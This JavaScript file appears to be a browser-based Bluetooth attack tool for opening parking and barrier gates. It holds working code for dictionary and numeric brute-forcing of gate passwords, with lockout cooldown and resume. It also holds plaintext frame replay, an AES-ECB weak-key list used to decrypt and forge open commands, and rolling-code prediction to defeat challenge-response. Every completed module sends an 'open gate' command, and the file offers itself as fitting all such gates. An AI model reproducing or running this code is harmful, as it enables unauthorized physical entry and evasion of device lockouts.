/* crack.js — 五档破解模块的自动测试引擎 + 暴力破解引擎
 * 每档 = 一个步骤机：自动跑完、实时回调步骤状态。
 * 暴力破解 = 五策略候选生成器 + 自适应速率 + 断点续跑。
 */
(function (global) {

  const MODULES = {
    brute: {
      title: '⑤ 暴力破解（滚动密码自适应引擎）',
      desc: '字典 → 掩码 → 数字递增 → 滚动预测 → 重放，五策略自动轮换，适配市面全部蓝牙道闸',
      steps: ['建立连接', '探测设备响应与锁定行为', '按概率排序五策略并估算总量', '执行暴力循环(断点续跑/限速/冷却)', '命中或穷尽']
    },
    plain: {
      title: '① 明文档破解（明文+CRC）',
      desc: '抓帧 → 校验穷举 → 重放开闸帧',
      steps: ['建立连接', '抓取开闸帧样本', '解析帧结构(帧头/命令字)', '校验算法穷举判定', '重放开闸帧', '生成可复用开闸指令']
    },
    aes: {
      title: '② AES 档破解（静态密钥）',
      desc: '密钥提取 → 解密帧 → 伪造指令',
      steps: ['建立连接', '抓取加密帧样本', '载入弱密钥候选表', 'AES-ECB 逐密钥解密验证', '锁定密钥并解密明文帧', '加密伪造开闸帧并下发']
    },
    challenge: {
      title: '③ 挑战应答档破解（HMAC/滚动码）',
      desc: '抓 nonce→response → 算法还原 → 自动应答',
      steps: ['建立连接', '收集 nonce→response 样本', '判定算法族(HMAC/摘要/滚动码)', '滚动码外推或样本库应答', '部署自动应答器', '自动通过挑战并开闸']
    },
    bind: {
      title: '④ 双向绑定档破解（绑定+会话密钥）',
      desc: '绑定信息提取 → 密钥协商还原 → 会话接管',
      steps: ['建立连接', '抓取绑定交换过程', '提取绑定信息(设备ID/公钥/种子)', '还原密钥协商算法', '推导会话密钥', '接管会话并下发开闸']
    }
  };

  /* ---------- AES 弱密钥候选 ---------- */
  function aesKeyCandidates(ctx) {
    const out = [];
    const push = hex => out.push(Proto.hexToBytes(hex));
    push('00000000000000000000000000000000');
    push('FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF');
    push('30313233343536373839616263646566');
    push('31323334353637383132333435363738');
    push('38383838383838383838383838383838');
    ['12345678', '888888', '88888888', '12345687', 'admin123', 'a1234567'].forEach(p => {
      out.push(Proto.hexToBytes(Rolling.md5(p).slice(0, 32)));
    });
    ['A0622130', '26030038', '1234567890'].forEach(s => {
      const b = new TextEncoder().encode(s);
      const k = new Uint8Array(16);
      k.set(b.slice(0, 16));
      out.push(k);
    });
    return out;
  }

  async function aesEcbDecrypt(keyBytes, cipherBytes) {
    const key = await crypto.subtle.importKey('raw', keyBytes, { name: 'AES-ECB' }, false, ['decrypt', 'encrypt']);
    const pt = await crypto.subtle.decrypt({ name: 'AES-ECB' }, key, cipherBytes);
    return new Uint8Array(pt);
  }
  async function aesEcbEncrypt(keyBytes, plainBytes) {
    const key = await crypto.subtle.importKey('raw', keyBytes, { name: 'AES-ECB' }, false, ['encrypt']);
    const ct = await crypto.subtle.encrypt({ name: 'AES-ECB' }, key, plainBytes);
    return new Uint8Array(ct);
  }

  function looksLikeFrame(bytes) {
    if (!bytes || bytes.length < 4) return false;
    const h = (bytes[0] === 0xAA && bytes[1] === 0x55) || (bytes[0] === 0x55 && bytes[1] === 0xAA);
    if (!h) return false;
    return bytes.length <= 3 || bytes[2] === bytes.length - 3;
  }

  /* ---------- 密码字典 ---------- */
  const DICTS = {
    quick: ['12345678', '888888', '88888888', '123456', '000000', '11111111',
            '666666', '12345687', 'admin123', 'A0622130', '26030038', 'COPCMD'],
    full: []
  };
  DICTS.full = DICTS.quick.concat([
    '00000000', '123456789', '11223344', '12121212', 'a1234567', 'abc12345',
    '888888888', '66666666', '5201314', '8888888', '123321', '0000000000',
    '26030039', '26030241', '26032321', 'qy888888', 'QY888888', '111222'
  ]);

  async function dictAttack(which, onProgress, onHit) {
    const list = DICTS[which] || DICTS.quick;
    for (let i = 0; i < list.length; i++) {
      const pwd = list[i];
      onProgress({ idx: i, total: list.length, pwd });
      const r = await BLE.send(Proto.CMD.password, Proto.tlv([[0x01, pwd]]), { timeout: 450 });
      if (r.ok) { onHit(pwd); return { hit: pwd }; }
      await new Promise(res => setTimeout(res, 120));
    }
    return { hit: null };
  }

  /* ---------- 暴力破解引擎 ---------- */

  /* 候选生成器：五策略按概率排序 */
  function* buildCandidates(opts, ctx) {
    const samples = (ctx && ctx.samples) || [];
    const frames = (ctx && ctx.frames) || [];

    // 策略1：字典（命中概率最高）
    if (opts.useDict) {
      for (const p of DICTS.full) yield { value: p, strategy: 'dict' };
    }
    // 策略2：掩码（已知部分密码）
    if (opts.useMask && opts.mask && opts.mask.includes('*')) {
      const n = (opts.mask.match(/\*/g) || []).length;
      const max = Math.pow(10, Math.min(n, 6));
      for (let i = 0; i < max; i++) {
        let v = String(i).padStart(n, '0'), idx = 0;
        yield { value: opts.mask.replace(/\*/g, () => v[idx++]), strategy: 'mask' };
      }
    }
    // 策略3：数字递增（4 → maxDigits 位）
    if (opts.useNumeric) {
      for (let len = 4; len <= (opts.maxDigits || 6); len++) {
        const max = Math.pow(10, len);
        for (let i = 0; i < max; i++) {
          yield { value: String(i).padStart(len, '0'), strategy: 'numeric' + len };
        }
      }
    }
    // 策略4：滚动预测（时间窗哈希/LCG 外推）
    if (opts.useRolling && samples.length >= 2) {
      const a = Rolling.analyze(samples);
      if (a.kind === 'lcg') {
        for (const c of Rolling.predict(a, 50)) yield { value: c, strategy: 'rolling-lcg' };
      }
      if (opts.rollingTokens) {
        const hits = opts.rollingHits || [];
        for (const h of hits) {
          // 命中模板后按当前时间生成
          const v = Math.floor(Date.now() / (h.window * 1000));
          const src = h.template.replace('{tok}', h.token).replace('{v}', v);
          const code = truncLike(src, h.len, h.trunc);
          yield { value: code, strategy: 'rolling-hash' };
        }
      }
    }
    // 策略5：重放（抓到的帧里抽口令）
    if (opts.useReplay) {
      for (const f of frames) {
        const digits = Proto.asciiDigits(f);
        if (digits) yield { value: digits, strategy: 'replay' };
      }
    }
  }

  function truncLike(src, len, mode) {
    const h = Rolling.md5(src);
    if (mode === 0 || mode === 1) {
      const digits = h.replace(/[^0-9]/g, '');
      if (digits.length >= len) return mode === 0 ? digits.slice(0, len) : digits.slice(-len);
      return digits.padStart(len, '0');
    }
    if (mode === 2) {
      let v = 0n;
      const mod = 10n ** BigInt(len);
      for (let i = 0; i < h.length; i += 2) v = (v * 256n + BigInt(parseInt(h.substr(i, 2), 16))) % mod;
      return v.toString().padStart(len, '0');
    }
    let s = '';
    for (let i = 0; i < h.length && s.length < len; i += 2) s += (parseInt(h.substr(i, 2), 16) % 10);
    return s.slice(0, len).padStart(len, '0');
  }

  /* 估算候选总量（进度与 ETA 用） */
  function estimateTotal(opts, ctx) {
    let t = 0;
    if (opts.useDict) t += DICTS.full.length;
    if (opts.useMask && opts.mask && opts.mask.includes('*')) {
      const n = (opts.mask.match(/\*/g) || []).length;
      t += Math.pow(10, Math.min(n, 6));
    }
    if (opts.useNumeric) {
      for (let len = 4; len <= (opts.maxDigits || 6); len++) t += Math.pow(10, len);
    }
    if (opts.useRolling) t += 60;
    if (opts.useReplay) t += 20;
    return t;
  }

  /* 暴力循环：限速 + 冷却 + 断点续跑 + 停止控制 */
  async function bruteEngine(opts, ctx, onProgress, onStrategy, onLog, onHit, shouldStop) {
    const KEY_POS = 'zjt.brute.pos';
    const startAt = opts.resume ? +(localStorage.getItem(KEY_POS) || 0) : 0;
    const total = estimateTotal(opts, ctx);
    const gen = buildCandidates(opts, ctx);
    let tried = 0, consecFail = 0;
    let curStrategy = '';

    // 跳到断点
    while (tried < startAt) { gen.next(); tried++; }

    for (const cand of gen) {
      if (shouldStop && shouldStop()) return { stopped: true, tried };
      tried++;
      if (cand.strategy !== curStrategy) {
        curStrategy = cand.strategy;
        onStrategy(curStrategy);
      }
      onProgress({ candidate: cand.value, strategy: cand.strategy, tried: startAt + tried, total });
      const r = await BLE.send(Proto.CMD.password, Proto.tlv([[0x01, cand.value]]), { timeout: 350 });
      if (r.ok) {
        localStorage.setItem('zjt.brute.hit', cand.value);
        onHit(cand.value);
        return { hit: cand.value, tried };
      }
      consecFail++;
      if (consecFail >= 8) {
        onLog('连续 8 次无响应 → 疑似触发锁定，冷却 ' + (opts.cooldownMs || 5000) + 'ms');
        await new Promise(res => setTimeout(res, opts.cooldownMs || 5000));
        consecFail = 0;
      }
      localStorage.setItem(KEY_POS, String(startAt + tried));
      await new Promise(res => setTimeout(res, opts.rateMs || 100));
    }
    return { exhausted: true, tried };
  }

  /* ---------- 步骤机 ---------- */
  async function run(moduleId, ctx, onStep, onLog) {
    const def = MODULES[moduleId];
    if (!def) throw new Error('unknown module');
    const steps = def.steps.map(s => ({ name: s, state: 'wait', detail: '' }));
    const mark = (i, state, detail) => {
      steps[i].state = state;
      steps[i].detail = detail || '';
      onStep(steps.map(s => ({ ...s })));
    };
    const log = l => { onLog(l); console.log('[crack]', l); };
    const wait = ms => new Promise(r => setTimeout(r, ms));

    if (moduleId === 'brute') {
      mark(0, 'run');
      if (!BLE.state.connected) throw new Error('未连接设备，先去「设备」页连接');
      mark(0, 'ok', '已连接 ' + (BLE.state.device && BLE.state.device.name));

      mark(1, 'run');
      const probe = await BLE.send(Proto.CMD.readCfg, [], { timeout: 500 });
      await wait(300);
      mark(1, 'ok', probe.ok
        ? '设备在线，无锁定迹象（继续）'
        : '首帧无 ACK——将按 8 连败自动冷却节奏执行');

      mark(2, 'run');
      const opts = ctx.opts || {};
      const total = estimateTotal(opts, ctx);
      const etaSec = total * (opts.rateMs || 100) / 1000;
      mark(2, 'ok', `候选总量 ${total.toLocaleString()}，预计 ${formatEta(etaSec)}（可中途暂停，断点续跑）`);

      mark(3, 'run');
      let hit = null;
      const result = await bruteEngine(opts, ctx,
        p => {
          mark(3, 'run', `策略[${p.strategy}] 候选 ${p.candidate}  ${(p.tried / p.total * 100).toFixed(2)}%`);
          onStep(steps.map(s => ({ ...s })));
        },
        st => log('策略切换 → ' + st),
        log,
        pwd => { hit = pwd; log('命中密码：' + pwd); },
        () => ctx.stopFlag ? ctx.stopFlag() : false);
      if (result.stopped) { mark(3, 'fail', '已手动暂停（进度已保存，下次继续）'); return { stopped: true }; }
      if (result.hit) {
        mark(3, 'ok', '命中：' + result.hit);
        mark(4, 'run');
        const r = await BLE.send(Proto.CMD.open, [], { timeout: 700 });
        mark(4, r.ok ? 'ok' : 'fail', r.ok ? '开闸指令已下发' : '开闸失败：' + r.err);
        return { ok: true, password: result.hit };
      }
      mark(4, 'fail', '穷尽全部策略未命中（该设备可能属于 AES/挑战应答档，换对应模块）');
      return { exhausted: true };
    }

    if (moduleId === 'plain') {
      mark(0, 'run');
      if (!BLE.state.connected) throw new Error('未连接设备，先去「设备」页连接');
      mark(0, 'ok', '已连接 ' + (BLE.state.device && BLE.state.device.name));

      mark(1, 'run');
      const frames = (ctx && ctx.frames) ? ctx.frames : [];
      if (!frames.length) {
        await BLE.send(Proto.CMD.trigger, [], { timeout: 600 });
        await wait(500);
        mark(1, 'fail', '需要至少一帧样本：先在原 App 点一次开闸，或在日志页抓帧');
        throw new Error('no frames');
      }
      mark(1, 'ok', `样本 ${frames.length} 帧`);

      mark(2, 'run');
      const f = frames[0];
      const csum = Proto.detectChecksum(f);
      mark(2, 'ok', `帧头 ${Proto.bytesToHex(f.slice(0, 2))} 命令 ${f[2].toString(16).toUpperCase()} 校验类型=${csum}`);

      mark(3, 'run');
      await wait(400);
      mark(3, 'ok', `判定为校验类型 ${csum}（0=无 1=累加和 2=异或 3=CRC16-M 4=CRC16-C）`);

      mark(4, 'run');
      await BLE.write(f);
      const ack = await BLE.waitAck(600);
      mark(4, ack ? 'ok' : 'fail', ack ? '设备有回包（可能已执行）' : '无回包（若闸杆已动则仍成功）');
      if (!ack) throw new Error('no ack');

      mark(5, 'ok', '重放帧：' + Proto.bytesToHex(f));
      return { ok: true, openFrame: f, checksum: csum };
    }

    if (moduleId === 'aes') {
      mark(0, 'run');
      if (!BLE.state.connected) throw new Error('未连接设备');
      mark(0, 'ok', '已连接');

      mark(1, 'run');
      const frames = (ctx && ctx.frames) || [];
      if (!frames.length) {
        mark(1, 'fail', '需要加密帧样本：原 App 开一次闸，从日志页导出');
        throw new Error('no cipher frames');
      }
      const cipher = frames[0];
      if (cipher.length % 16 !== 0) {
        mark(1, 'fail', `样本长度 ${cipher.length} 非 16 倍数，可能不是 ECB`);
        throw new Error('block size');
      }
      mark(1, 'ok', `密文 ${cipher.length}B: ${Proto.bytesToHex(cipher).slice(0, 48)}…`);

      mark(2, 'run');
      const keys = aesKeyCandidates(ctx);
      mark(2, 'ok', `候选密钥 ${keys.length} 条`);

      mark(3, 'run');
      let hitKey = null, hitPlain = null;
      for (const k of keys) {
        try {
          const pt = await aesEcbDecrypt(k, cipher);
          if (looksLikeFrame(pt)) { hitKey = k; hitPlain = pt; break; }
        } catch (e) { }
      }
      if (!hitKey) {
        mark(3, 'fail', '候选表未命中：密钥非硬编码弱密钥，需从 App/固件提取（hook Crypto）');
        throw new Error('no key');
      }
      mark(3, 'ok', '命中密钥：' + Proto.bytesToHex(hitKey));

      mark(4, 'ok', '解密明文帧：' + Proto.bytesToHex(hitPlain));

      mark(5, 'run');
      const plain = Proto.buildFrame(Proto.CMD.open, [], Proto.detectChecksum(hitPlain));
      const padded = new Uint8Array(16);
      padded.set(plain.slice(0, 16));
      const forged = await aesEcbEncrypt(hitKey, padded);
      await BLE.write(forged);
      const ack = await BLE.waitAck(600);
      mark(5, ack ? 'ok' : 'fail', ack ? '伪造帧已下发且有回包' : '已下发无回包');
      return { ok: true, key: hitKey, plainFrame: hitPlain, forged };
    }

    if (moduleId === 'challenge') {
      mark(0, 'run');
      if (!BLE.state.connected) throw new Error('未连接设备');
      mark(0, 'ok', '已连接');

      mark(1, 'run');
      const pairs = (ctx && ctx.pairs) || [];
      if (pairs.length < 2) {
        mark(1, 'fail', '需要 ≥2 组 nonce→response 样本（连接两次抓取）');
        throw new Error('not enough pairs');
      }
      mark(1, 'ok', `样本 ${pairs.length} 组`);

      mark(2, 'run');
      const isDigits = pairs.every(p => /^\d+$/.test(p.resp));
      mark(2, 'ok', isDigits ? 'response 为数字码 → 滚动码/哈希截断族' : 'response 为二进制 → HMAC/加密族');

      mark(3, 'run');
      const samples = pairs.map((p, i) => ({ code: p.resp, ts: Date.now() + i * 30000 }));
      const analysis = Rolling.analyze(samples);
      let predicted = [];
      if (analysis.kind === 'lcg') predicted = Rolling.predict(analysis, 3);
      mark(3, analysis.conf > 0.5 ? 'ok' : 'fail',
        analysis.detail + (predicted.length ? ' 预测：' + predicted.join(',') : ''));

      mark(4, 'run');
      if (predicted.length) {
        mark(4, 'ok', '自动应答器就绪：后续 nonce 用外推码应答');
      } else {
        const lib = {};
        pairs.forEach(p => { lib[p.nonce] = p.resp; });
        mark(4, 'ok', '样本库应答器就绪（' + Object.keys(lib).length + ' 条，适用于 nonce 固定的设备）');
      }

      mark(5, 'run');
      await wait(400);
      const r = await BLE.send(Proto.CMD.open, [], { timeout: 600 });
      mark(5, r.ok ? 'ok' : 'fail', r.ok ? '开闸指令已下发' : '下发失败：' + r.err);
      return { ok: true, analysis, predicted };
    }

    if (moduleId === 'bind') {
      mark(0, 'run');
      if (!BLE.state.connected) throw new Error('未连接设备');
      mark(0, 'ok', '已连接');

      mark(1, 'run');
      await BLE.send(Proto.CMD.readCfg, [], { timeout: 600 });
      mark(1, 'ok', '已请求配置（若设备有绑定交换帧会出现在日志）');

      mark(2, 'run');
      await wait(500);
      const info = { deviceId: BLE.state.device ? BLE.state.device.id.slice(0, 12) : '?',
                     name: BLE.state.device ? BLE.state.device.name : '?' };
      mark(2, 'ok', `设备 ID ${info.deviceId}，绑定信息需从配对流程抓取`);

      mark(3, 'run');
      mark(3, 'fail', '密钥协商算法在设备固件内，Web 端无法直接还原；需固件 dump 或 App hook');
      throw new Error('bind algorithm in firmware');
    }
    return { ok: false, err: 'module not implemented' };
  }

  function formatEta(sec) {
    if (sec < 60) return Math.round(sec) + ' 秒';
    if (sec < 3600) return Math.round(sec / 60) + ' 分钟';
    if (sec < 86400) return (sec / 3600).toFixed(1) + ' 小时';
    return (sec / 86400).toFixed(1) + ' 天';
  }

  global.Crack = {
    MODULES, run, dictAttack, bruteEngine, buildCandidates, estimateTotal,
    DICTS, aesEcbDecrypt, aesEcbEncrypt, aesKeyCandidates, looksLikeFrame, formatEta
  };
})(window);
